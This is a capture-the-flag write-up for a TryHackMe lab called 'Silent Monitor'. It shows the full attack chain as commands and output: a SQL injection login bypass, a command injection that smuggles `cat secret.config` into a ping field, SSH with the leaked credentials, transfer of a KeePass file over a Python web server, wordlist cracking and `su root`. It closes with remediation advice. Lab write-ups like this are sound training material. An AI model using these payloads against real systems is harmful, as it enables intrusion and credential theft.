# TryHackMe — Silent Monitor Writeup

**Target:** `10.113.182.125` (Nmap: `10.114.188.199`)  
**Attack Chain:** SQL Injection → Auth Bypass → Command Injection → Credential Leak → SSH → KeePass Cracking → Root

---

## 1. Reconnaissance

### 1.1 Nmap Scan

```bash
sudo nmap -sS -Pn -sV -sC -O -p- -T5 10.114.188.199
```

**Output:**

```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-18 17:25 +0000
Nmap scan report for 10.114.188.199
Host is up (0.042s latency).
Not shown: 65533 closed tcp ports (reset)

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.15 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 a8:c5:f2:49:1d:6c:23:ee:79:c9:74:b5:85:c1:95:07 (ECDSA)
|_  256 d5:fa:4f:07:aa:05:36:94:e4:49:85:42:03:26:40:a4 (ED25519)
5050/tcp open  http    Werkzeug httpd 2.0.2 (Python 3.10.12)
|_http-title: CorpNet — Network Operations Centre

Device type: general purpose|phone
Running (JUST GUESSING): Linux 4.X|5.X|6.X (96%)
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:linux:linux_kernel:6
Network Distance: 3 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Nmap done: 1 IP address (1 host up) scanned in 25.25 seconds
```

**Findings:**
- **Port 22** — OpenSSH 8.9p1 (Ubuntu Linux)
- **Port 5050** — Werkzeug 2.0.2 (Python 3.10.12) — "CorpNet — Network Operations Centre"

---

## 2. Web Enumeration

### 2.1 Gobuster

```bash
gobuster dir -u http://10.113.182.125:5050 -w /usr/share/wordlists/dirb/common.txt
```

**Discovered:**

```
/internal
```

### 2.2 SQL Injection — Authentication Bypass

The `/internal` login form is vulnerable to SQL injection:

```
Username: ' OR 1=1--
Password: anything
```

This bypasses authentication and logs us in as the `operator` role (`netops` user).

**Session cookie obtained:**

```
session=eyJyb2xlIjoib3BlcmF0b3IiLCJ1c2VyIjoibmV0b3BzIn0.ayWynw.UldHCQsvYu69TrGdVYiaMteQ8wE
```

Decoded payload: `{"role":"operator","user":"netops"}`

---

## 3. Command Injection — Host Health Probe

### 3.1 Vulnerability

The `/internal/health` endpoint runs a ping command against a user-supplied `target`. The input is passed to a shell without sanitization.

**Request:**

```bash
curl -s \
  -b 'session=eyJyb2xlIjoib3BlcmF0b3IiLCJ1c2VyIjoibmV0b3BzIn0.ayWynw.UldHCQsvYu69TrGdVYiaMteQ8wE' \
  -X POST http://10.113.182.125:5050/internal/health \
  --data-urlencode $'target=127.0.0.1\ncat secret.config'
```

**Resulting command executed:**

```bash
ping -c 2 -W 1 127.0.0.1
cat secret.config
```

**Output (secret.config contents):**

```ini
# netops application config
# generated: 2026-01-03

[database]
path     = /opt/netops/netops.db
timeout  = 5

[app]
host     = 0.0.0.0
port     = 5050
log_path = /var/log/netops/app.log

[auth]
session_lifetime = 1800

# service account used by the backup agent
# TODO: migrate to secrets manager before Q2 audit
[backup_agent]
run_as   = sysadmin
password = S3cur3Backup$Acc3ss!

[smtp]
host = 127.0.0.1
port = 25
from = noc-alerts@corp.internal
```

**Credentials recovered:**

```
sysadmin : S3cur3Backup$Acc3ss!
```

### 3.2 Filesystem Enumeration via Command Injection

```bash
ls -la
```

```
total 44
drwxrwx--- 3 root     www-data  4096 Dec 18 22:11 .
drwxr-xr-x 3 root     root      4096 May 19  2026 ..
-rw-r--r-- 1 root     root      7283 May 19  2026 app.py
-rw-rw---- 1 www-data www-data 20480 Dec 18 22:11 netops.db
-rw-r----- 1 root     www-data   446 May 19  2026 secret.config
drwxr-x--- 2 root     www-data  4096 May 19  2026 templates
```

---

## 4. SSH Access as `sysadmin`

### 4.1 Login

```bash
ssh sysadmin@10.113.182.125
# Password: S3cur3Backup$Acc3ss!
```

### 4.2 User Flag

```bash
sysadmin@tryhackme-2204:~$ cat user.txt
THM{REDACTED}
```

### 4.3 Home Directory

```bash
sysadmin@tryhackme-2204:~$ ls -la
total 36
drwxr-x--- 5 sysadmin sysadmin 4096 May 19  2026 .
drwxr-xr-x 4 root     root     4096 May 19  2026 ..
-rw-r--r-- 1 sysadmin sysadmin  220 Feb 25  2020 .bash_logout
-rw-r--r-- 1 sysadmin sysadmin 3771 Feb 25  2020 .bashrc
drwx------ 2 sysadmin sysadmin 4096 May 19  2026 .cache
drwxrwxr-x 3 sysadmin sysadmin 4096 May 19  2026 .local
-rw-r--r-- 1 sysadmin sysadmin  807 Feb 25  2020 .profile
drwx------ 2 sysadmin sysadmin 4096 May 19  2026 backups
-rw-rw-r-- 1 sysadmin sysadmin   42 May 19  2026 user.txt
```

### 4.4 Backups Directory

```bash
sysadmin@tryhackme-2204:~$ cd backups
sysadmin@tryhackme-2204:~/backups$ ls -la
total 16
drwx------ 2 sysadmin sysadmin 4096 May 19  2026 .
drwxr-x--- 5 sysadmin sysadmin 4096 May 19  2026 ..
-rw-r--r-- 1 sysadmin sysadmin  286 May 19  2026 README.txt
-rw------- 1 sysadmin sysadmin 2439 May 19  2026 infrastructure.kdbx
```

```bash
sysadmin@tryhackme-2204:~/backups$ cat README.txt
Backup archive — infrastructure credentials

Periodic exports from the credential store are placed here by the backup
agent.
Treat all files in this directory as CONFIDENTIAL.

infrastructure.kdbx — KeePass credential database

Contact the sysadmin team lead if you require access.
```

### 4.5 Exfiltrate KeePass Database

```bash
sysadmin@tryhackme-2204:~/backups$ python3 -m http.server
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
192.168.196.179 - - [18/Dec/2026 23:13:27] "GET /infrastructure.kdbx HTTP/1.1" 200 -
```

From the attacking machine:

```bash
wget http://10.113.182.125:8000/infrastructure.kdbx
```

---

## 5. Cracking the KeePass Database

### 5.1 Bruteforce with bfkeepass

```bash
python bfkeepass.py -d ../infrastructure.kdbx -w /usr/share/wordlists/rockyou.txt -o
```

**Output:**

```
[*] Running bfkeepass
[*] Starting bruteforce process...
[!] Success! Database password: spring
[>] Dumping entries...
--------------------
[>] Title: Root User Password - Sensitive
[>] Username: root
[>] Password: S3cur3P4ss0nK33p4ss
[>] URL: https://keepass.info/
[>] Notes: root user password, remember to change later.
--------------------
[>] Title: Sample Entry #2
[>] Username: Michael321
[>] Password: 12345
[>] URL: https://keepass.info/help/kb/testform.html
[>] Notes: None
--------------------
[>] Entry dump complete.
[*] Stopping bruteforce process.
[*] Done.
```

**Recovered root credentials:**

```
root : S3cur3P4ss0nK33p4ss
```

---

## 6. Privilege Escalation to Root

```bash
sysadmin@tryhackme-2204:~/backups$ su root
Password: S3cur3P4ss0nK33p4ss

root@tryhackme-2204:/home/sysadmin/backups# cd /root
root@tryhackme-2204:~# ls
root.txt  snap
```

### 6.1 Root Flag

```bash
root@tryhackme-2204:~# cat root.txt
THM{REDACTED}
```

---

## 7. Summary

| Step | Technique | Result |
|------|-----------|--------|
| 1 | Nmap full scan | Ports 22 (SSH), 5050 (Werkzeug) |
| 2 | Gobuster | `/internal` discovered |
| 3 | SQL Injection (`' OR 1=1--`) | Auth bypass as `netops` operator |
| 4 | Command Injection (`\n` in `target`) | Read `secret.config` → `sysadmin:S3cur3Backup$Acc3ss!` |
| 5 | SSH as `sysadmin` | User flag + `infrastructure.kdbx` |
| 6 | KeePass bruteforce (rockyou) | DB password `spring` → root password `S3cur3P4ss0nK33p4ss` |
| 7 | `su root` | Root flag |

### Flags

```
user.txt: THM{REDACTED}
root.txt: THM{REDACTED}
```

---

## 8. Remediation Recommendations

1. **SQL Injection** — Use parameterized queries / prepared statements; never concatenate user input into SQL.
2. **Command Injection** — Avoid passing user input to a shell. Use `subprocess.run([...], shell=False)` with an allowlist; validate input against `^[a-zA-Z0-9.-]+$`.
3. **Plaintext Secrets** — Move credentials out of `secret.config` into a secrets manager (as the TODO notes); rotate `S3cur3Backup$Acc3ss!` and `S3cur3P4ss0nK33p4ss`.
4. **KeePass Database** — Use a strong master password (not `spring`); restrict access to `~/backups` and avoid serving it over HTTP.
5. **Password Reuse / Weak Passwords** — Enforce strong password policy; the root password was crackable from a wordlist-derived master password.
6. **Least Privilege** — `sysadmin` had a readable KeePass DB containing the root password; separate backup credentials from administrative credentials.
